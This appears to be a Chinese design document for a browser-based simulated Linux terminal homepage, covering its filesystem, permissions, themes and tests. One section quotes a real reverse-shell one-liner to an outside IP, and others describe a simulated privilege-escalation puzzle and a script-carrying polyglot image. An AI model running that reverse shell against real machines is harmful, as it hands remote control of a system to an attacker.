  /** Restyling is a page capability. A real terminal leaves this out. */
  style?: HostStyle
}
```

可选能力用 `?` 标记。`style` 就是例子：浏览器有它，CLI 没有，所以同一个命令在真终端里会**诚实地报错**而不是静默失败：

```237:240:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/commands/site.ts
    run(ctx, args) {
      const host = ctx.host.style
      if (!host) return { code: 1, stderr: 'style: this terminal cannot restyle itself\n' }
```

### 5.2 命令不画像素

`vim` / `md` / `pdf` 只返回一个 `stage` 描述，由 UI 决定怎么呈现：

```52:55:D:/LEARNING_RESOURCE/HomePage/packages/core/src/shell/context.ts
export type Stage =
  | { kind: 'vim'; path: string | null; filename: string; text: string }
  | { kind: 'md'; title: string; text: string; base: string }
  | { kind: 'pdf'; title: string; url: string }
```

于是 `packages/web/src/ui/present.ts` 可以给 `md` 挂 Markdown 渲染、给 `pdf` 挂 `<iframe>`，而 core 完全不知道这两件事。`vim` 的引擎也在 web 侧（`ui/vim/engine.ts`），但它保存文件时仍然走 core：

```252:263:D:/LEARNING_RESOURCE/HomePage/packages/web/src/ui/present.ts
async function saveBuffer(ctx: ShellCtx, path: string, text: string): Promise<{ error: string | null; notice: string }> {
  ctx.rt.fs.begin()
  try {
    writeFile(ctx.rt.fs, path, text, false)
    const note = await seal(ctx)
    return { error: null, notice: note.trim() }
  } catch (err) {
    if (ctx.rt.fs.inTx()) ctx.rt.fs.abort()
    return { error: err instanceof Error ? err.message : String(err), notice: '' }
  }
}
```

**「怎么编辑」是 UI 的自由，「写不写得到」是内核的规则。**

### 5.3 主循环

```17:40:D:/LEARNING_RESOURCE/HomePage/packages/web/src/ui/loop.ts
export async function shellLoop(
  view: TermView,
  ctx: ShellCtx,
  opts: { intro?: string; onPrompt?: () => void; onCommand?: (line: string, code: number) => void },
): Promise<'logout' | 'exit' | 'closed'> {
  ctx.host = view
  view.onTab = (line) => {
    const result = completeLine(line, ctx)
    view.setInput(result.line)
    if (result.matches.length > 1 && result.line === line) {
      view.print(`${result.matches.slice(0, 80).join('  ')}\n`, 'dim')
    }
  }
  if (opts.intro) await view.print(opts.intro, 'out', { maxMs: INTRO_MS_MAX })
  // /etc/profile, then ~/.profile. A login shell does this once, before the
  // first prompt, and so does this one.
  const profile = await runProfile(ctx)
  if (profile) await view.print(profile)
```

`ctx.host = view` 这一行就是全部接线：`TermView` 实现 `Host`，于是 `cat` 的 `readStdin`、`passwd` 的 `askSecret`、`scp` 的 `pickFiles` 都指向同一个 textarea。

### 5.4 终端设备

| tty 的职责 | `TermView` 的实现 |
| --- | --- |
| 行编辑、光标 | 隐藏 `<textarea>`（中文输入法候选框能跟随光标） |
| `Ctrl-C` → `SIGINT` | 事件 → `{ type: 'interrupt' }` |
| `Ctrl-D` → EOF | 事件 → `{ type: 'eof' }` |
| Tab 补全 | `onTab` → `completeLine` |
| 分页 | `.pager` DOM + `space/b/j/k/g/G/q` |
| `TERM=xterm-256color` | 真解析 SGR 颜色、OSC 8 链接、OSC 5522 动画 |

还差一格：一个 emoji 不是两个字符格。它来自另一个字体（Segoe UI Emoji、
Apple Color Emoji），在这里实测宽度是 **2.5 格**，而列宽计算只给它留了 2 格。
一个 `ls` 行里有三个图标，后面每一列就会多走 1.5 格——看起来就像「字符错了」，
而且越靠右越明显。

修法不是假定一个比例，而是**量一次**，再让字形缩到真正的两格：

```ts
private calibrateGlyphs() {
  const cell = this.charWidth()
  const probe = document.createElement('span')
  probe.textContent = '📄'
  // ...
  const emoji = probe.getBoundingClientRect().width
  const scale = Math.min(1, (cell * 2) / emoji)
  document.documentElement.style.setProperty('--glyph-scale', scale.toFixed(4))
}
```

`.glyph { font-size: calc(1em * var(--glyph-scale, 0.8)) }`，而渲染器把每个
emoji 单独包进 `.glyph`。在这个机器上量出 `0.8009`，字形宽度正好 2.00 格，
于是 `index` 的 14 行路径全部落在第 43 列。换平台、换字号都会重新量一次，
因为比例写在 `:root` 上而 `em` 跟着字号走。

### 5.5 主题：一份词表，两种产物

主题不再是 CSS 文件，而是**值表**。`app.css` 是骨架，读大约五十个自定义属性；一个 `.theme` 文件只提供这些名字的值，不写选择器、不写规则。这份切分让「样式」成为一个值表而不是一张样式表，也让它将来可以被挂载（§2.6 的设备层）。

词表就是 schema，写在 `format.ts` 里：

```ts
export const TOKENS: Readonly<Record<string, TokenKind>> = {
  '--bg': 'color',
  '--fg': 'color',
  // ...
  '--col-inset': 'length',
  '--font-mono': 'font',
}
```

解析器按 kind 校验，并拒绝一切能逃出声明或发起请求的东西——`.theme` 是不可信输入：

```ts
/** Nothing a value may carry: a fetch, an escape, or a way out of the declaration. */
const FORBIDDEN = /url\s*\(|expression\s*\(|@|;|\{|\}|\/\/|\\/i
```

`--bg` 是必填的，因为**浏览器 chrome 和 light/dark 都从它推导**，主题不能自相矛盾。于是 `themes/index.ts` 里原来那张手写的 `CHROME` 表消失了：

```ts
const paint = chrome(name)   // { color: --bg, scheme: light|dark }
root.style.colorScheme = paint.scheme
document.querySelectorAll('meta[name="theme-color"]').forEach((meta) => {
  meta.setAttribute('content', paint.color)
})
```

编译发生在构建期，这是刻意的：`index.html` 在首帧前就设好 `data-theme`，所以颜色必须在样式表里，而不是挂载后由脚本补上。`vite/themes.ts` 把 `.theme` 编成同一个 CSS 模块，`format.ts` 是唯一的校验处，因此浏览器和构建期不可能各说各话：

```14:18:D:/LEARNING_RESOURCE/HomePage/packages/web/src/main.ts
import './ui/app.css'
// The palette is data: each `.theme` file is compiled to CSS by vite/themes.ts,
// so the colours are in the stylesheet before the first paint and a value typo
// fails the build instead of blanking the page.
import 'virtual:theme.css'
import.meta.glob('./ui/themes/*.css', { eager: true })
```

值在 `.theme`，规则留在 `.css`。像 `terminator` 这种有彩带、织纹和印章的主题，那 15 段选择器级规则仍写在 `terminator.css` 里，只读 token：

```css
:root[data-theme="terminator"] .pane {
  background-image:
    repeating-linear-gradient(90deg, var(--weave-warp) 0 1px, transparent 1px var(--woven-gap)),
    repeating-linear-gradient(0deg, var(--weave-weft) 0 1px, transparent 1px var(--woven-gap));
}
```

「名单与文件夹脱钩」这个曾经真实发生过的 bug，守卫从「文件存在」升级为「每个 `.theme` 都能解析」，并且构建会直接拒绝两边不一致：

```text
[theme-data] Could not load virtual:theme.css: swiss.theme:53: --bgcolour is not a token this page reads
[theme-data] Could not load virtual:theme.css: theme: zzz.theme is not listed in names.ts
```

这一步不改变任何行为：逐条比对生成前后两份主题的 token 值，48 / 33 条全部一致（仅压缩器把 `0.032` 写成 `.032`）。

`--glyph-scale` 量一次就好，但把它接进渲染时我犯了一个错：拆分的函数在
「这一行没有 emoji」时返回了空节点，于是所有纯文本都变成空白。`ls` 和 `index`
没暴露它（每行都有图标），`cat` 一句话就把问题照出来了。

修法不是再加一个 `if`，而是把「拆」这件事做成纯函数、可以单测，并且把
**不许丢字**写成断言：

```ts
// packages/web/src/ui/glyph.ts
export function glyphRuns(value: string): GlyphRun[]
// runs.map((run) => run.text).join('') === value, always
```

`term.ts` 只负责把 run 变成节点，判断只剩「一个纯文本 run → 直接给文本节点」。
测试里那句 `never loses a character, whatever the mix` 覆盖了空串、纯文本、
单个 emoji、emoji 在中间、变体选择符、ZWJ、中文混排——这类 bug 一旦复发会立刻红。

---

## 6. 与 Linux 原生的异同

### 6.1 已经对齐的

| 机制 | Linux | 这里 |
| --- | --- | --- |
| 分层存储 | overlayfs（lower / upper / whiteout） | `image` / `local` / `tomb` |
| 删除的可逆性 | 删 whiteout 即恢复 | `restore` 命令 |
| DAC 三类位 | owner/group/other | ✅ |
| 补充组 | 进程有一组 gid | `user.groups` 名字数组 |
| 父目录 `x` | 路径可达性 | `assertSearch` |
| sticky | 只限制删除 | `assertUnlink` |
| setuid | exec 时换 euid | `execIdentity` |
| 写文件清 setuid | ✅ | ✅（除非 `CAP_FSETID`） |
| capabilities | ✅ | ✅ 八个 |
| 账户 | `/etc/passwd` `/etc/group` `/etc/shadow` | ✅ 真解析 |
| 登录 shell | 读 `/etc/profile`、`~/.profile` | `runProfile` |
| `umask` | ✅ | ✅ |
| `/proc` | 合成文件系统 | ✅ |
| 挂载表 | `/proc/mounts` | ✅ |
| 会话设备 | `/dev` + `devfs` | `mount` / `umount`；`/dev/null` 吞写 |
| 退出状态 | ✅ | `CommandResult.code` |
| 管道/重定向 | ✅ | ✅（字符串而非流） |
| ANSI | ✅ | SGR / OSC 8 / OSC 5522 |

### 6.2 有意不同的

| 项 | Linux | 这里 | 为什么 |
| --- | --- | --- | --- |
| 进程 | `fork` + `execve` | 一次函数调用 | 浏览器里没有进程 |
| 信号 | `SIGINT` 打断阻塞调用 | UI 事件，打断不了 `await` | 同上 |
| 后台任务 | ✅ | 拒绝 | 没有调度器 |
| 命令替换 | ✅ | 拒绝 | 需要子上下文 |
| 事务 | 无 | 每条命令一个 | 屏幕上不该出现半成品 |
| 未知用户登录 | 拒绝 | 建一个会话级账户 | 站点需要「谁都能进」 |
| `/etc/perm` | 无 | 构建期元数据表 | 静态产物只存字节 |

### 6.3 完全缺失的

硬链接、符号链接、字符设备的读写语义（`/dev/null` 除外）、FIFO、`mmap`、`atime`/`ctime`、xattr、ACL、`O_APPEND` 原子性、文件锁、quota、`tar`/`gzip`、`awk`/`sed`、job control、`/proc` 里的真实进程条目。

---

## 7. 已知边界

1. **权限不是访问控制。** `/fs/etc/shadow` 是静态资源，`fetch` 直接取走。终端里的 DAC 是真的，HTTP 层永远是 0755。
2. **`/etc/shadow` 的哈希可被直接下载**，强度只到「看起来真」。
3. **影子文件是单个文件**，被标成会话级，所以同一会话里 root 改密码也不会持久化。
4. **两个标签页是两台机器**，共享一份「最后写入者获胜」的快照。
5. **`/proc` 只有本进程**。`ps` 仍然读 `mnt` 的 pane 列表，而不是遍历 `/proc/<pid>`。
6. **setgid 只清除、不生效**；`CAP_SETGID` 目前没有消费点。

---

## 8. 最小实现与各层增量

这个站点上叠了很多个人设计：主题、打字动画、门牌、彩蛋、音乐。为了不把「我的设计」误当成「框架」，这里把它拆成几刀，每一刀都能独立成立。

### 8.1 四件套

最小实现不是代码行数，而是四个类型。只要它们在，站点就成立；其余都是往这四件套里加内容。

```ts
// 1. 一棵只读文件树
class VirtualFS {
  read(user, path): Node
  readdir(user, path): string[]
  stat(user, path): Stat
}

// 2. 一个命令 = 一个结构体
interface CommandSpec { name: string; usage: string; run(ctx, args, stdin): CommandResult }
interface CommandResult { code: number; stdout?: string; stderr?: string; pager?: string }

// 3. 一个执行器：一行 = 一个事务
function runLine(line: string, ctx: ShellCtx): Promise<CommandResult>

// 4. 一块屏幕：不解析业务，只呈现字段
print(text: string): Promise<void>
```

外加上限很小的第五件：`Host` 全是可选端口，最小实现是 `{}`。这正是「真终端里 `style` 会失败」的来源——能力由宿主声明，shell 只负责问。

**约 600–700 行**：`vfs.ts` 的读路径、`parser.ts`、去掉函数与管道的 `runner.ts`、`term.ts` 的 `print`、`ansi.ts`。这就是 `ls` / `cat` / `cd` / `pwd` / `exit` 能跑起来的全部。

### 8.2 三个稳定版本

| 版本 | 加什么 | 成立的样子 |
| --- | --- | --- |
| 一 · 只读浏览器 | `image` + 四件套 | 一条命令读一个文件；不写、不登录 |
| 二 · 加 overlay | `local` + tombstone + 事务 | 能编辑、删除、`restore`、上传，刷新后还在 |
| 三 · 加身份 | `/etc/passwd` + DAC + `/etc/perm` | `su` / `sudo` / `setuid` / `ssh` 才有意义 |

三刀的顺序是硬的：overlay 依赖事务，身份依赖「谁能读哪个字节」。再往上的功能都不改变这三层的假设。

### 8.3 之后都是增量

- **语言层**：管道、重定向、glob、alias、function、变量展开。砍掉后站点退化为「一次一条命令的阅读器」，但依然成立。
- **身份层下游**：capability、`setuid`、`su` / `sudo` / `ssh`。建立在 DAC 上，不引入新的读写语义。
- **呈现层**：主题、打字动画、`/etc/landing`、`/etc/issue`、图标、prose/等宽、OSC 8 链接、pager、stage（md/pdf/vim）。全是「同一份 stdout 的另一种画法」。
- **结构层**：tmux 的 pane / window / session。只是一个布局树，命令通过 `SessionHost` 端口访问。
- **社交层**：guestbook、mail、scp、wget、restore。
- **设备层**：`/dev`、`mount` / `umount`、style / speaker / null。把「页面能力」伪装成文件系统的一部分。
- **玩具层**：`cowsay`、`fortune`、`figlet`、`lolcat`、`aafire`、`sl`、`yes`、`matrix`…… 它们不改任何签名，只消费 `stdout`，所以是可拔掉的：删掉 `fun.ts`、`toys.ts`、`figlet.ts`、`fire.ts`，站点其他部分一行不动。

玩具层值得单独说一句，因为它是「内容仍然是文件」这条规则的极端例子：
```text
/usr/share/cowsay/*.cow        ASCII 画，$eyes / $tongue / $thoughts 三个占位符
/usr/share/fortune/*.fortune   % 分隔的条目
/usr/share/figlet/*.flf        figlet 1991 年那套字体格式
```

`cowsay -l`、`fortune -l`、`figlet -L` 扫的都是目录，所以加一头牛、一句鸡汤或一副字体是**往目录里放一份文本**，不是改代码。这也是为什么 `.cow`、`.fortune`、`.flf` 必须进 `kernel/formats.ts` 的文本扩展名表——那是构建期「哪些文件交给 `cat`」的唯一一份名单。

两处不能违反的细节：

- **气泡按 `displayWidth` 折行。** 中文是两格，按字符折行会让气泡变成锯齿；按格折行，`fortune | cowsay` 的中文气泡才是一个矩形。
- **`.flf` 的头部数错一位就全错。** 签名是 `flf2a` 加硬空格字符，所以字段表以硬空格开头：`commentLines` 是第 6 项。读错一位会把每个字形整体挪几行，而这种错看起来像「字体画得不好」——所以有一条测试专门盯它。

`aafire` 是这套约束最好的例子：aalib 的火本身不需要时钟（底行定温、向上随机衰减、按阶梯选字符），所以算法原样保留；丢掉的是循环。一次调用是一叠帧，每帧逐行显现，就是一个「输出是一个字符串」的 shell 能做到的全部。随机源是注入的而不是模块里的 `Math.random`，所以 `-s` 能固定它，测试也能盯它。

玩具层旁边还住着一个**谜题**，它不是一层功能，是内容 + 一个已经存在的道具的组合：Ada 的 `hello.log` 说她开了个网络服务，`message.json` 说私钥在线上，于是 `ss` 看到 `127.0.0.1:8080 httpd`、`curl` 以 root 身份列出 `/root/backup/`、下载的私钥因为落在 umask 上是 `0644` 而被 `sshd` 拒绝、`chmod 600` 之后 `ssh -i` 拿到 root。这条链路里没有任何为谜题新写的代码：`curl` 只是「以 root 读 VFS」，`ssh` 只是「检查私钥的 mode」。**谜题之所以成立，是因为 §3 的权限模型是真的**——这是它和一块写着「hack me」的牌子最大的区别。

谜题的唯一代价是 `curl` 这个命令存在：它只服务这一条链路，删掉它，谜题就只剩一段没人验证得动的话。

### 8.5 两个窗格之间的一条连接

反弹 shell 的命令是这么写的：

```sh
bash -i >& /dev/tcp/192.168.1.102/7777 0>&1
```

意思是「把这个交互式 shell 的标准输出、标准错误都送到那个地址，标准输入也从那里读」。它成立需要三样东西：一个**进程**（`bash -i` 要在后台活下去）、一个**可双向读写的文件描述符**（`>&` 与 `0>&1`），以及一个**socket**。这三样这台机器一样都没有，所以原命令在这里只会得到三条不同的错误，而不是一条含糊的「不支持」。

但它的**形状**可以复现，而且是真的复现：`Runtime` 里有一张 socket 表，两个 pane 共享它。

```ts
export interface Wire {
  readonly peer: string
  write(text: string): void
  read(): Promise<string | null>
  drain(): string
  close(): void
}
```

一条连接是**两个邮箱**：`Mailbox` 是一个队列加至多一个等待的读者。`nc -l 7777` 拿监听那一端，`> /dev/tcp/127.0.0.1/7777` 的那条命令拿客户端那一端，于是字节真的从一栏流到另一栏。`ss` 读 `rt.net.listening()`，所以它列出的端口和真实持有的一致。

三处有意为之的取舍：

- **`0>&1` 是一个 flag，不是一次伪造的 dup。** 靠字符串传 I/O 的 shell 没有描述符可以复制，所以它只在 fd 1 是 socket 时才有意义；否则明确报错。含糊地接受它，才是这台机器唯一不该做的事。
- **`sh -i` 不 spawn 任何东西。** 它就是当前 pane，阻塞在一个邮箱上，用 `ctx.reexec` 跑收到的每一行。所以 `ps` 里没有第二个 shell——它本来就没有。诚实的地方在于：连接是真的，进程不是。
- **主机名被忽略。** `/dev/tcp/10.0.0.1/7777` 和 `/dev/tcp/127.0.0.1/7777` 是同一个页面里的同一张表。没有路由就没有路由，说「连不上那台机器」比假装连得上要好。

一个实现细节值得记下来：监听端在**写一行之后**不能睡固定时长再读。太短，回复落在下一个提示符之后；太长，每一行都拖。所以它读到「安静 90ms 为止」——对端是一个 shell，它没法预先说自己要发几个 chunk。

**谜题和它是同一种东西的两面**：`curl` 之所以能读到 `/root/backup/id_rsa`，是因为它带着 `ROOT` 身份读 VFS；`sh -i` 之所以能把 shell 交出去，是因为两栏共享一张表。两者都不是漏洞，是同一个「端口」设计的两处出口。

### 8.6 一张会执行的图片（polyglot）

`tiv` 需要把像素变成字符，而 shell 不能解码 JPEG。所以解码交给页面，通过一个新端口：

```ts
image?: (src: string, cols: number, rows: number) => Promise<string | null>
```

页面用 canvas 把图画到目标尺寸，读回像素，每两个像素行合成一个 `▀`：前景色是上半格，背景色是下半格。为此 ANSI 解析器加了真彩色（`38;2;r;g;b` / `48;2;r;g;b`）——十六色调色板给不出一个像素的颜色。

**polyglot 是另一件事。** 一个 JPEG 在 `FF D9` 结束，解码器到那里就停；后面的字节对它是垃圾，对 shell 是文本。所以同一个文件有两个读者：

```text
/home/ada/Otis Steel Company.jpg
│                                                          │
├── 686 977 字节的照片 ──► tiv（canvas 解码）              │
└── 913 字节的 #! 脚本 ──► sh（同一个解释器）              │
```

实现上有三处必须这样：

- **trailer 在构建期找，运行时只有上传能找。** 浏览器看不到构建产物二进制的字节，所以 `vite/content.ts` 读文件、找出 EOI 后的 `#!`、把脚本放进 manifest 的 `script` 字段。上传的图片走另一条路：`writeBinary` 解 data URL 的 base64 再扫一遍，所以 `scp` 一张 polyglot 也能执行。
- **`tiv` 永不执行。** 它画完图，如果发现 `script` 就多打一行提醒：「这张图带着脚本，画它没有跑它」。展示与执行的区别必须留在读者手里。
- **执行按文件名解析，不受 PATH 限制。** `scriptOnPath` 现在把带 `/` 的名字当作路径，否则「文件就在眼前却说 command not found」是最没用的回答。

这是整台机器里**唯一一处「同一份字节是两种东西」**的地方，所以它也是最值得写清楚的一处：一个文件可以被展示、也可以被执行，区别不在文件里，在读它的人以为自己看的是什么。

判断一条功能属于哪一层，可以用一个问题：**去掉它，`runLine` 的签名要不要改？** 要改，就是框架；不改，就是内容。到目前为止只有 8.1 的四件套和 DAC 会改签名。

### 8.4 测试策略：契约与细节

测试按同一把尺子裁：**断言不变量（单调、有界、拒绝、往返、派生一致）的留；断言常量、文案、排版、比率的删。**

理由是成本不对称：细节测试的维护成本不高，但它会在你换设计时先红，把「我想换个字体」变成「先改 15 个用例」。

当前 238 个用例的分布：

| 组 | 用例 | 守的是什么 |
| --- | --- | --- |
| 文件系统与权限 | 55 | overlay 三层、tombstone、DAC、capability、setuid、`/proc` 与 `/dev` 的派生一致 |
| shell 与脚本 | 53 | 管道与重定向、函数与递归上限、链接不进管道、mode 位、`/etc/profile`、批处理的定义隔离与深度、PATH 上的 `#!` |
| 远程与窗格 | 15 | relay 校验、地址解析、工作树边界、分屏与最后一个 pane |
| 呈现 | 17 | ANSI 三族转义、motion 的三条承诺、landing/issue 能读能降级、主题名单与文件夹不脱钩 |
| 编辑器 | 4 | 编辑、搜索、未保存拒退、保存请求 |
| 架构门 | 28 | 规范文件存在、门自己不假绿 |
| 新访客 | 6 | `/etc/skel` 铺进 home、`index` 指向自己的目录与上一层、`style set` 的校验与挂载 |
| 玩具 | 18 | 中文气泡是矩形、`fortune \| cowsay`、`\| lolcat` 不改文字、`-f` 选牛、`yes \| head`、`rev` 中文、`cal` 的 9/10 间距、`apt-get moo`、三明治、`sl` |
| 字体与火 | 22 | `.flf` 头部字段不错位、字形行数、字距开关、按词换行、缺字回落；火的底行定温、顶端冷却、种子可复现、帧在变 |
| 连接 | 13 | 端口唯一、连接拒绝、一个方向两个方向的字节、断开读 null；反弹 shell 的整条链路，包括对端挂断后监听端自己收尾 |
| 图片与 polyglot | 13 | EOI/IEND 定位、trailer 提取、上传也能扫到、`tiv` 只画不跑、按路径执行、没有 trailer 时明确报错 |

谜题的测试是**故意不存在的**（§7 已经说过它是故事）。它的每一步都被别的测试间接守着：`curl` 以 root 读 VFS 走的是 `ROOT` 身份，`sshd` 拒绝 `0644` 私钥走的是 `readKey` 的 mode 检查，`ssh` 换 uid 走的是 setuid 那条用例。换句话说，把谜题的测试删掉没有让它裸奔——它脚下是权限层的地板。

刻意不测的：具体配色、停顿毫秒、`tree` 的每个开关、vim 的每个按键、`mail status` 的逐行文案、图标 glyph、`ls -n` 的排版。这些都属于「改了不算坏」。

---

## 附：文件地图

```text
content/                      硬盘：页面 + 账户 + 挂载点
  etc/passwd group shadow     账户
  etc/perm                    构建期元数据例外
  etc/caps                    非 root 的 capability
  etc/profile                 登录脚本（含 PATH）
  etc/skel/                   新账号的 home 骨架：那份指南
  home/ada/hello.log          谜题的第一句话
  home/ada/message.json       谜题的第二句话
  root/backup/id_rsa          0600；httpd 以 root 读得到，shell 读不到
  usr/local/bin/              随机器发布的脚本：tour garden rain skin
  usr/share/cowsay/           牛：一份 .cow 一头，$eyes 等占位符
  usr/share/fortune/          鸡汤与格言，% 分隔条目
  usr/share/figlet/           字体：真正的 .flf
  bin/passwd                  4755，唯一能写 shadow 的文件
packages/core/                内核 + shell，无 DOM
  kernel/vfs.ts               三种路径 + 事务
  kernel/policy.ts            DAC + mode 解析
  kernel/caps.ts              capabilities
  kernel/perm.ts              构建期元数据
  kernel/proc.ts              /proc 合成层
  kernel/dev.ts               /dev 设备节点
  kernel/accounts.ts          账户、哈希、登录、/etc/skel
  kernel/formats.ts           哪些扩展名算文本（构建与 CLI 共用一份）
  style/theme.ts              主题词表、解析、校验、编译
  shell/runner.ts             一行命令 = 一个事务
  shell/commands/*.ts         82 个命令
  shell/commands/run.ts       sh / source，以及 PATH 上的 #! 查找
  shell/commands/art.ts       banner / anim / frame
  shell/commands/fun.ts       cowsay / cowthink / fortune / lolcat
  shell/commands/figlet.ts    figlet：从 .flf 排一副字
  shell/commands/fire.ts      aafire：热场、阶梯、一叠帧
  shell/commands/nc.ts        nc：连接的一端
  shell/commands/tiv.ts       tiv：把图片画成字符
  kernel/polyglot.ts          图片的结尾在哪里，尾巴里的脚本从哪里开始
  net/socket.ts               两个 pane 之间的一条连接（邮箱 + 端口表）
  shell/figlet.ts             .flf 解析与字距（纯函数）
  shell/commands/toys.ts      sl / yes / rev / cal / matrix / apt-get / make
  shell/commands/net.ts       ip / ss / curl / ssh —— 谜题就住在这里
  app/profile.ts              登录脚本
  app/devices.ts              会话设备表
  app/system.ts               挂载 /proc /dev / tmpfs
packages/web/                 浏览器：终端、主题、IndexedDB
  ui/audio.ts                 扬声器：一个 <audio>，循环、按需加载
  ui/image.ts                 tiv：canvas 解码，▀ 一格两像素
  ui/themes/*.theme           色板与度量：值，不写规则
  ui/themes/*.css             规则：彩带、织纹、印章
packages/cli/                 同一套 core，真终端
vite/content.ts               content/ → manifest（含元数据）
vite/themes.ts                .theme → CSS，构建期编译
```
